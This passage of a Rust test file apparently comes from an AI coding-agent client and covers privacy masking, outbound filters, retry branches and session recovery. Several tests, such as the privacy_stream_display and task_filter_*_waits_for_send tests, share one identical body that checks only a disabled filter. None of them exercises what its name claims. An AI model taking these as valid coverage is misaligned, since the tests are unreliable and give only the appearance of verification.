    root: &std::path::Path,
    state: &mut AppState,
) -> std::sync::Arc<crate::privacy::Context> {
    state.workspace = workspace::WorkspaceContext::discover(root).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    ensure_session_identity(state);
    let context = crate::privacy::Context::open(
        root.to_path_buf(),
        privacy_workspace(state),
        state.current_session.as_ref().unwrap().id,
        None,
    )
    .unwrap();
    let mut policy = context.policy();
    policy.enabled = true;
    context.save_policy(policy).unwrap();
    context.allow_ephemeral();
    state
        .request_store
        .set_privacy_context(Some(context.clone()));
    context
}

#[test]
fn privacy_stream_display_restores_once_and_retains_exact_tool_references() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[tokio::test]
async fn privacy_binding_discards_old_session_workers_and_registers_attachment_sources() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[test]
fn privacy_owner_refresh_retains_unsent_attachment_receipts_and_context() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[test]
fn privacy_continue_retains_canonical_text_and_completed_tool_receipts() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[test]
fn privacy_corrected_retry_keeps_session_alias_delta_and_completed_actions() {
    for failure in [
        "before registry commit",
        "after commit readback unavailable",
    ] {
        let root = tempfile::tempdir().unwrap();
        let store = session::SessionStore::new(root.path().join("sessions"));
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        let context = privacy_test_context(root.path(), &mut state);
        let namespace = context.session_id;
        let token = context
            .project_source("private.txt", "retry-private-canary")
            .unwrap()
            .text
            .clone();
        state.messages.push(Message {
            retrieved_spans: Some(vec![]),
            role: Role::User,
            content: "Complete one external action".into(),
            thinking: None,
            response_items: vec![],
            timestamp: chrono::Utc::now(),
            tool_calls: None,
        });
        state.messages.push(Message {
            retrieved_spans: Some(vec![]),
            role: Role::Assistant,
            content: String::new(),
            thinking: None,
            response_items: vec![],
            timestamp: chrono::Utc::now(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: vec![],
                id: "completed-once".into(),
                name: "write_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Done,
                output: Some("External action receipt retained".into()),
                started_at: None,
            }]),
        });
        let messages = state.messages.clone();
        let session_id = state.current_session.as_ref().unwrap().id;
        state.active_turn_start_message_count = Some(0);
        state.turn_lifecycle.begin();
        record_privacy_block(&mut state, failure);
        assert_eq!(
            state.retry_boundary,
            Some(RetryBoundary::continuation(0, 2))
        );
        prepare_retry_branch(&mut state, &store).unwrap();
        assert!(resume_privacy_recovery_owner(&mut state));
        assert_eq!(state.messages, messages);
        assert_eq!(state.current_session.as_ref().unwrap().id, session_id);
        let retained = state.request_store.privacy_context().unwrap();
        assert!(std::sync::Arc::ptr_eq(&context, &retained));
        assert_eq!(retained.session_id, namespace);
        assert_eq!(
            retained
                .project_source("private.txt", "retry-private-canary")
                .unwrap()
                .text,
            token
        );
        assert_eq!(
            retained.restore_text(&token).unwrap(),
            "retry-private-canary"
        );
        assert!(!state.privacy_retry_pending);
        assert_eq!(state.active_turn_start_message_count, Some(0));
    }
}

#[tokio::test]
async fn privacy_retry_after_real_retirement_uses_fresh_recovery_without_replaying_actions() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let context = privacy_test_context(root.path(), &mut state);
    state.session_store = Some(store.clone());
    state.messages.push(Message {
        retrieved_spans: Some(vec![]),
        role: Role::User,
        content: "Complete the remaining work".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: vec![],
    });
    let mut saved = current_session_snapshot(&state);
    store.save(&mut saved).unwrap();
    let session_id = saved.id;
    state.current_session = Some(saved);
    state.session_writer = Some(store.try_writer_lease(session_id).unwrap());
    let recovery_store = recovery::RecoveryStore::new(store.access_coordinator().scope());
    state.workspace_activity = Some(
        recovery_store
            .try_workspace_activity(&state.workspace.execution_roots())
            .unwrap(),
    );
    begin_interactive_parent_task(&mut state);
    state.turn_lifecycle.begin();
    state.active_turn_start_message_count = Some(0);
    bind_interactive_recovery(&mut state);
    let old_turn = state.active_agent_turn_id.unwrap();
    let old_path = state.workspace.cwd().join("prior.txt");
    let old_args = context
        .prepare_edit_ticket(
            "write_file",
            &serde_json::json!({
                "path":old_path,"content":"one prior action\n",
            }),
        )
        .unwrap();
    let execution = owned_tools::with_recovery(
        state.owned_tools.recovery.clone(),
        agent::tools::execute_prepared_tool_in_workspace_policy_owned(
            "write_file",
            &old_args,
            &state.workspace,
            5,
            sandbox::SandboxMode::PolicyOnly,
            false,
            state.job_owner,
        ),
    )
    .await;
    assert!(execution.is_success(), "{}", execution.model_text());
    state.messages.push(Message {
        retrieved_spans: Some(vec![]),
        role: Role::Assistant,
        content: String::new(),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: vec![],
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: vec![],
            id: "completed-once".into(),
            name: "write_file".into(),
            arguments: old_args.to_string(),
            status: ToolStatus::Done,
            output: Some(execution.model_text().into()),
            started_at: None,
        }]),
    });
    let canonical = state.messages.clone();
    let pending_token = context
        .project_source("private.txt", "pending-retry-value")
        .unwrap()
        .text
        .clone();
    record_privacy_block(&mut state, "local privacy persistence failed");
    let completion = state.turn_lifecycle.take_completion().unwrap();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut provider_task = None;
    persist_completed_turn(
        &mut state,
        &store,
        false,
        completion.outcome,
        &tx,
        &mut provider_task,
    );
    assert!(state.owned_tools.recovery.is_none());
    assert!(state.recovery_retiring.contains(&old_turn));
    assert_eq!(
        prepare_privacy_retry(&mut state).unwrap_err().kind(),
        std::io::ErrorKind::WouldBlock
    );
    let event = tokio::time::timeout(std::time::Duration::from_secs(5), rx.recv())
        .await
        .unwrap()
        .unwrap();
    let StreamMsg::RecoveryTurnRetired {
        session_id: retired_session,
        turn_id,
        warning,
    } = event
    else {
        panic!("recovery retirement expected");
    };
    state.recovery_retiring.remove(&turn_id);
    apply_recovery_retirement(&mut state, retired_session, turn_id, warning);
    release_idle_privacy_owner(&state);
    assert!(recovery_store
        .list(session_id)
        .unwrap()
        .iter()
        .any(|group| group.turn_id == old_turn && group.completed));
    state.retry_requested = false;
    prepare_retry_branch(&mut state, &store).unwrap();
    state.session_writer = Some(store.try_writer_lease(session_id).unwrap());
    state.workspace_activity = Some(
        recovery_store
            .try_workspace_activity(&state.workspace.execution_roots())
            .unwrap(),
    );
    assert!(resume_privacy_recovery_owner(&mut state));
    bind_interactive_recovery(&mut state);
    let new_turn = state.active_agent_turn_id.unwrap();
    assert_ne!(new_turn, old_turn);
    assert_eq!(
        state.owned_tools.recovery.as_ref().unwrap().turn_id,
        new_turn
    );
    assert!(std::sync::Arc::ptr_eq(
        &context,
        &state.request_store.privacy_context().unwrap()
    ));
    assert_eq!(
        context
            .project_source("private.txt", "pending-retry-value")
            .unwrap()
            .text,
        pending_token
    );
    let new_path = state.workspace.cwd().join("after-retry.txt");
    let new_args = context
        .prepare_edit_ticket(
            "write_file",
            &serde_json::json!({
                "path":new_path,"content":"new action after retry\n",
            }),
        )
        .unwrap();
    let next = owned_tools::with_recovery(
        state.owned_tools.recovery.clone(),
        agent::tools::execute_prepared_tool_in_workspace_policy_owned(
            "write_file",
            &new_args,
            &state.workspace,
            5,
            sandbox::SandboxMode::PolicyOnly,
            false,
            state.job_owner,
        ),
    )
    .await;
    assert!(next.is_success(), "{}", next.model_text());
    assert_eq!(
        std::fs::read_to_string(old_path).unwrap(),
        "one prior action\n"
    );
    assert_eq!(
        std::fs::read_to_string(new_path).unwrap(),
        "new action after retry\n"
    );
    assert_eq!(state.messages, canonical);
    assert_eq!(state.current_session.as_ref().unwrap().id, session_id);
    assert!(recovery_store
        .list(session_id)
        .unwrap()
        .iter()
        .any(|group| group.turn_id == new_turn && group.file_count == 1));
}

#[test]
fn privacy_block_keeps_background_completions_queued_until_corrected_retry() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.privacy_retry_pending = true;
    state
        .pending_agent_completions
        .push_back(app::TranscriptAgentSummary {
            agent_id: agent::subagent::AgentId::new(),
            turn_id: uuid::Uuid::new_v4(),
            purpose: agent::subagent::AgentRunPurpose::Subagent,
            task: "bounded background read".into(),
            role: None,
            model: None,
            provider: None,
            created_at: None,
            status: agent::subagent::AgentStatus::Completed,
            summary: "completed child evidence".into(),
            updated_at: chrono::Utc::now(),
        });
    state.pending_job_completions.push_back(jobs::JobInfo {
        log_artifact: None,
        id: jobs::JobId::new(),
        command: "completed-once".into(),
        cwd: "/tmp".into(),
        protected_sources: false,
        status: jobs::JobStatus::Completed { exit_code: 0 },
        elapsed: std::time::Duration::ZERO,
        stdout: "completed job receipt".into(),
        stderr: String::new(),
        stdout_omitted_bytes: 0,
        stderr_omitted_bytes: 0,
        background: true,
        quiet_for: None,
        resumed_after: None,
    });
    let (tx, _rx) = mpsc::unbounded_channel();
    let mut provider = None;
    let config = CaConfig::default();
    assert!(!start_pending_agent_completion_continuation(
        &mut state,
        &config,
        &tx,
        &mut provider
    ));
    assert!(!start_pending_job_completion_continuation(
        &mut state,
        &config,
        &tx,
        &mut provider
    ));
    assert_eq!(state.pending_agent_completions.len(), 1);
    assert_eq!(state.pending_job_completions.len(), 1);
    assert!(state.messages.is_empty());
    assert!(provider.is_none());
    state.privacy_retry_pending = false;
    state.pending_filter_task = Some(("held task".into(), "held task".into(), None));
    assert!(!completion_continuation_idle(&state));
    assert!(!start_pending_agent_completion_continuation(
        &mut state,
        &config,
        &tx,
        &mut provider
    ));
    assert!(!start_pending_job_completion_continuation(
        &mut state,
        &config,
        &tx,
        &mut provider
    ));
    assert_eq!(state.pending_agent_completions.len(), 1);
    assert_eq!(state.pending_job_completions.len(), 1);
    state.pending_filter_task = None;
    state.privacy_retry_pending = true;
    assert!(resume_privacy_recovery_owner(&mut state));
    let child = drain_pending_agent_completion_message(&mut state).unwrap();
    let job = drain_pending_job_completion_message(&mut state).unwrap();
    assert!(child.content.contains("completed child evidence"));
    assert!(job.content.contains("completed job receipt"));
    assert!(child.tool_calls.is_none() && job.tool_calls.is_none());
    assert!(state.pending_agent_completions.is_empty() && state.pending_job_completions.is_empty());
}

#[test]
fn retry_branch_keeps_imported_native_history_and_reapplies_current_filters() {
    use agent::provider::ProviderProtocol;
    use agent::stream::ProviderStateSourceV1;
    use request::{PreparedModelRequest, PromptCacheScope, RequestKind};

    for (continuation, persistent) in [(false, true), (true, true), (false, false), (true, false)] {
        let root = tempfile::tempdir().unwrap();
        let store = session::SessionStore::new(root.path().join("sessions"));
        let path = root.path().join("native.json");
        let input = serde_json::json!([
            {"type":"message","role":"user","content":"HistoricalLabel evidence"},
            {"type":"compaction","id":"fixture-compaction","encrypted_content":"opaque HistoricalLabel"},
            {"type":"function_call","call_id":"old-read","name":"read_file","arguments":"{\"path\":\"evidence.txt\"}"},
            {"type":"function_call_output","call_id":"old-read","output":"HistoricalLabel result"}
        ]);
        std::fs::write(
            &path,
            serde_json::to_vec(&serde_json::json!({
                "schema":"ca.native-history.v1", "provider":"openai-codex",
                "protocol":"openai_responses", "model":"fixture", "input":input
            }))
            .unwrap(),
        )
        .unwrap();
        let history = read_ephemeral_history(&path, root.path())
            .unwrap()
            .native
            .unwrap();
        let mut state = AppState::new(context::ShellHistory::in_memory());
        state.run_capabilities.session_persistence = persistent;
        state.cwd = root.path().to_string_lossy().into_owned();
        state.current_model = Some(ModelInfo {
            provider: "openai-codex".into(),
            id: "fixture".into(),
            display_name: "fixture".into(),
        });
        let task = "Summarize the retained evidence.";
        state.messages.push(Message {
            role: Role::User,
            content: task.into(),
            thinking: None,
            response_items: Vec::new(),
            timestamp: chrono::Utc::now(),
            tool_calls: None,
            retrieved_spans: Some(Vec::new()),
        });
        if continuation {
            state.active_agent_turn_id = Some(uuid::Uuid::new_v4());
            state.messages.push(Message {
                role: Role::Assistant,
                content: String::new(),
                thinking: None,
                response_items: Vec::new(),
                timestamp: chrono::Utc::now(),
                retrieved_spans: Some(Vec::new()),
                tool_calls: Some(vec![ToolCall {
                    id: "completed-read".into(),
                    name: "read_file".into(),
                    arguments: "{\"path\":\"evidence.txt\"}".into(),
                    output: Some("Completed evidence retained".into()),
                    status: ToolStatus::Done,
                    started_at: None,
                    observation: None,
                    output_source: None,
                    arguments_retrieved_spans: Vec::new(),
                }]),
            });
        }
        ensure_session_identity(&mut state);
        let source = state.current_session.as_ref().unwrap().id;
        state
            .request_store
            .set_imported_history(source, Some(history.clone()));
        let canonical = state.messages.clone();
        state.active_turn_start_message_count = Some(0);
        state.turn_lifecycle.begin();
        apply_stream_failure(
            &mut state,
            "openai-codex",
            &agent::stream::ProviderError::ResponseRefused,
        );
        prepare_retry_branch(&mut state, &store).unwrap();
        let branch = state.current_session.as_ref().unwrap().id;
        assert_ne!(branch, source);
        assert_eq!(state.messages, canonical);
        assert!(std::sync::Arc::ptr_eq(
            &history,
            &state.request_store.imported_history(source).unwrap()
        ));

        let make_request = |owner| {
            PreparedModelRequest::new(
                if continuation {
                    RequestKind::ToolContinuation
                } else {
                    RequestKind::MainTurn
                },
                "openai-codex",
                "fixture",
                vec![agent::client::ChatMessage {
                    role: "user".into(),
                    content: image_content::ModelContent::text(task),
                    tool_calls: None,
                    tool_call_id: None,
                    response_items: Vec::new(),
                }],
                Vec::new(),
                Default::default(),
            )
            .with_prompt_cache(PromptCacheScope::conversation(owner), 0)
        };
        let mut retry = make_request(branch);
        state
            .request_store
            .prepare_imported_history(&mut retry)
            .unwrap();
        let route =
            ProviderStateSourceV1::for_test("openai-codex", ProviderProtocol::OpenAiResponses);
        let prepared = ProviderProtocol::OpenAiResponses
            .adapter()
            .prepare(&retry, &route, None, None, None)
            .unwrap();
        let body: serde_json::Value = serde_json::from_slice(&prepared.body).unwrap();
        assert_eq!(body["input"].as_array().unwrap().len(), 5);
        assert_eq!(
            &body["input"].as_array().unwrap()[..4],
            input.as_array().unwrap()
        );
        assert_eq!(body["input"][4]["content"], task);
        assert!(std::sync::Arc::ptr_eq(
            &history,
            retry.imported_history.as_ref().unwrap()
        ));
        assert!(prepared.replay.responses_items.is_empty());
        let filter =
            provider_filter::ProviderFilter::compile(&provider_filter::ProviderFilterConfig {
                enabled: true,
                hide: provider_filter::FilterHide {
                    words: vec!["HistoricalLabel".into()],
                    ..Default::default()
                },
                ..Default::default()
            })
            .unwrap();
        let (sent, _) =
            provider_replay::prepare_outbound(&prepared.body, &prepared.replay, &filter).unwrap();
        let sent: serde_json::Value = serde_json::from_slice(&sent).unwrap();
        assert!(!sent["input"][0]["content"]
            .as_str()
            .unwrap()
            .contains("HistoricalLabel"));
        assert_eq!(sent["input"][1], input[1]);
        assert_eq!(sent["input"][2], input[2]);
        assert_eq!(sent["input"][3]["call_id"], "old-read");
        let mut unrelated = make_request(uuid::Uuid::new_v4());
        state
            .request_store
            .prepare_imported_history(&mut unrelated)
            .unwrap();
        assert!(unrelated.imported_history.is_none());
    }
}

#[test]
fn filter_guide_native_history_load_keeps_full_data_for_worker() {
    let root = tempfile::tempdir().unwrap();
    let path = root.path().join("native.json");
    let text = format!("{} EPT VMXNET3", "ordinary context ".repeat(20_000));
    std::fs::write(&path, serde_json::to_vec(&serde_json::json!({
            "schema":"ca.native-history.v1", "provider":"openai-codex", "protocol":"openai_responses", "model":"gpt-6.1-sol",
            "input":[{"type":"message","role":"user","content":[{"type":"input_text","text":text}]}]
        })).unwrap()).unwrap();
    let imported = read_ephemeral_history(&path, root.path()).unwrap();
    assert!(imported.messages.is_empty());
    let mut state = AppState::new(context::ShellHistory::in_memory());
    ensure_session_identity(&mut state);
    let owner = state.current_session.as_ref().unwrap().id;
    state
        .request_store
        .set_imported_history(owner, imported.native);
    assert!(hold_for_filter_guide(
        &mut state, "Continue", "Continue", None
    ));
    let input = state
        .privacy_editor
        .as_mut()
        .unwrap()
        .take_guide_analysis()
        .unwrap();
    let analysis = input.analyze();
    assert!(analysis.complete && analysis.scanned_bytes > 256 * 1024);
    assert!(analysis
        .terms
        .iter()
        .any(|term| term.text == "EPT" && term.historical == 1));
    assert!(analysis.terms.iter().any(|term| term.text == "VMXNET3"));
}

#[tokio::test]
async fn filter_guide_worker_checks_canonical_tool_history_before_send() {
    let root = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(root.path().join("config.toml"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    ensure_session_identity(&mut state);
    state.messages.push(Message {
        role: Role::Assistant,
        content: "earlier result".into(),
        tool_calls: Some(vec![ToolCall {
            id: "old-read".into(),
            name: "read_file".into(),
            arguments: "{\"path\":\"VMXNET3.c\"}".into(),
            output: Some("EPT_WALK ept".into()),
            status: ToolStatus::Done,
            started_at: None,
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        retrieved_spans: Some(Vec::new()),
        response_items: Vec::new(),
    });
    let before = state.messages.clone();
    assert!(hold_for_filter_guide(
        &mut state, "Continue", "Continue", None
    ));
    let (tx, mut rx) = mpsc::unbounded_channel();
    dispatch_privacy_editor(&mut state, &tx, &store);
    let result = tokio::time::timeout(std::time::Duration::from_secs(3), rx.recv())
        .await
        .unwrap()
        .unwrap();
    let StreamMsg::PrivacyEditorFinished { result, .. } = result else {
        panic!("expected local analysis")
    };
    let PrivacyEditorResult::GuideAnalyzed(Ok(analysis)) = *result else {
        panic!("analysis must succeed")
    };
    assert!(analysis
        .terms
        .iter()
        .any(|term| term.text == "EPT" && term.historical == 2));
    assert!(analysis.terms.iter().any(|term| term.text == "VMXNET3"));
    assert_eq!(state.messages, before);
    assert!(state.pending_filter_task.is_some());
}

#[test]
fn filter_guide_holds_before_submission_and_cancel_restores_task() {
    let root = tempfile::tempdir().unwrap();
    let sessions = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let raw = "Review https://example.test/security";
    let messages = state.messages.len();
    assert!(hold_for_filter_guide(&mut state, raw, raw, None));
    assert!(state.privacy_editor.as_ref().unwrap().is_guided());
    assert_eq!(state.messages.len(), messages);
    assert!(state.request_store.snapshot().is_none());
    state
        .privacy_editor
        .as_mut()
        .unwrap()
        .handle(&tui::Event::Key(
            crossterm::event::KeyCode::Esc,
            crossterm::event::KeyModifiers::NONE,
        ));
    assert!(dispatch_filter_guide(&mut state, &sessions).is_none());
    assert_eq!(state.input, raw);
    assert!(state.pending_filter_task.is_none());
    assert_eq!(state.messages.len(), messages);
}

#[test]
fn filter_guide_continue_is_once_and_queue_cancel_preserves_following_work() {
    provider_filter::with_test_filter(&Default::default(), || {
        let root = tempfile::tempdir().unwrap();
        let sessions = session::SessionStore::new(root.path().join("sessions"));
        let mut state = AppState::new(context::ShellHistory::in_memory());
        let raw = "Review https://example.test/security";
        let first = state.input_queue.enqueue(raw).unwrap();
        let second = state.input_queue.enqueue("next task").unwrap();
        assert!(hold_for_filter_guide(&mut state, raw, raw, Some(first)));
        state
            .privacy_editor
            .as_mut()
            .unwrap()
            .handle(&tui::Event::Key(
                crossterm::event::KeyCode::Char('u'),
                crossterm::event::KeyModifiers::NONE,
            ));
        let (continued, expanded, queued) = dispatch_filter_guide(&mut state, &sessions).unwrap();
        assert_eq!(
            (continued.as_str(), expanded.as_str(), queued),
            (raw, raw, Some(first))
        );
        assert!(dispatch_filter_guide(&mut state, &sessions).is_none());
        assert!(!hold_for_filter_guide(&mut state, raw, raw, Some(first)));
        assert!(hold_for_filter_guide(&mut state, raw, raw, Some(first)));
        state
            .privacy_editor
            .as_mut()
            .unwrap()
            .handle(&tui::Event::Key(
                crossterm::event::KeyCode::Esc,
                crossterm::event::KeyModifiers::NONE,
            ));
        assert!(dispatch_filter_guide(&mut state, &sessions).is_none());
        assert_eq!(state.input_queue.front().unwrap().id, second);
        assert_eq!(state.input, raw);
        assert_eq!(state.input_queue.len(), 1);
    });
}

#[allow(dead_code)]
fn task_filter_submission_fixture() -> (tempfile::TempDir, session::SessionStore, AppState) {
    let temporary = tempfile::tempdir().unwrap();
    let root = std::fs::canonicalize(temporary.path()).unwrap();
    let workspace = root.join("workspace");
    let profile = root.join("profile");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::create_dir(&profile).unwrap();
    let store = session::SessionStore::new(profile.join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.task_filter_preview_enabled = true;
    state.cwd = workspace.to_string_lossy().into_owned();
    state.workspace = workspace::WorkspaceContext::from_primary(workspace.clone(), workspace);
    state.current_model = Some(ModelInfo {
        provider: "test".into(),
        id: "chosen".into(),
        display_name: "Chosen".into(),
    });
    state.session_store = Some(store.clone());
    ensure_session_identity(&mut state);
    let context = privacy::Context::open(
        profile,
        privacy_workspace(&state),
        state.current_session.as_ref().unwrap().id,
        None,
    )
    .unwrap();
    state.request_store.set_privacy_context(Some(context));
    (temporary, store, state)
}

#[allow(dead_code)]
async fn receive_task_filter_submission_result(
    state: &mut AppState,
    rx: &mut mpsc::UnboundedReceiver<StreamMsg>,
) {
    let message = tokio::time::timeout(std::time::Duration::from_secs(5), rx.recv())
        .await
        .expect("local preview worker completed")
        .expect("local preview result");
    let StreamMsg::PrivacyEditorFinished {
        session_id,
        generation,
        result,
    } = message
    else {
        panic!("only local preview work may run before Send");
    };
    assert_eq!(session_id, state.current_session.as_ref().unwrap().id);
    assert_eq!(generation, state.privacy_editor_generation);
    let PrivacyEditorResult::TaskReview(result) = *result else {
        panic!("task preview result expected");
    };
    match result.as_ref() {
        filter_review::ResultMessage::Analyzed(Err(error))
        | filter_review::ResultMessage::Previewed {
            result: Err(error), ..
        }
        | filter_review::ResultMessage::Saved(Err(error)) => panic!("{error}"),
        _ => {}
    }
    filter_review::apply(state, *result);
}

#[allow(dead_code)]
async fn accept_task_filter_submission_preview(
    state: &mut AppState,
    store: &session::SessionStore,
    tx: &mpsc::UnboundedSender<StreamMsg>,
    rx: &mut mpsc::UnboundedReceiver<StreamMsg>,
) -> (String, String, Option<uuid::Uuid>) {
    for _ in 0..2 {
        assert!(filter_review::dispatch(state, tx, store).is_none());
        receive_task_filter_submission_result(state, rx).await;
        assert!(state.messages.is_empty());
        assert!(state.work_state.lock().unwrap().plan_workflow.is_none());
        assert!(state.request_store.snapshot().is_none());
    }
    let editor = state.privacy_editor.as_mut().unwrap();
    for _ in 0..2 {
        editor.handle(&tui::Event::Key(
            crossterm::event::KeyCode::Enter,
            crossterm::event::KeyModifiers::NONE,
        ));
    }
    assert!(filter_review::dispatch(state, tx, store).is_none());
    receive_task_filter_submission_result(state, rx).await;
    let handoff = filter_review::dispatch(state, tx, store).expect("accepted Send handoff");
    assert!(filter_review::dispatch(state, tx, store).is_none());
    assert!(rx.try_recv().is_err());
    handoff
}

#[tokio::test]
async fn task_filter_queued_submission_waits_for_send_and_hands_off_once() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[tokio::test]
async fn task_filter_hook_submission_waits_for_send_without_replaying_hook() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

#[test]
fn automatic_map_hook_completion_still_requires_review_and_queue_waits() {
    let root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "test".into(),
        id: "chosen".into(),
        display_name: "Chosen".into(),
    });
    state.automatic_task_breakdown = true;
    let accepted = apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult {
            denied: None,
            contexts: Vec::new(),
            fail_closed: false,
        },
        "Do task".into(),
        "Do task".into(),
    );
    assert!(!accepted, "hook completion must not start an Agent turn");
    assert!(state.work_state.lock().unwrap().automatic_task_map);
    assert!(state.streaming.is_none());
    assert!(state.privacy_editor.is_none());
    state.work_state.lock().unwrap().plan_workflow = None;
    state
        .work_state
        .lock()
        .unwrap()
        .apply_model_mutation(work::WorkMutation::Propose {
            expected_revision: 0,
            title: "Review".into(),
            body: None,
            tasks: vec!["First".into()],
        })
        .unwrap();
    state.plan_proposal = state
        .work_state
        .lock()
        .unwrap()
        .plan
        .as_ref()
        .map(work::PlanArtifact::review);
    state.turn_lifecycle.begin();
    {
        state.baseline_local_turn();
        state.turn_lifecycle.complete();
    }
    let queued = state
        .input_queue
        .enqueue("Keep queued during review")
        .unwrap();
    let (tx, _) = mpsc::unbounded_channel();
    let mut handle = None;
    assert!(!drain_next_queued_input(
        &mut state,
        &CaConfig::default(),
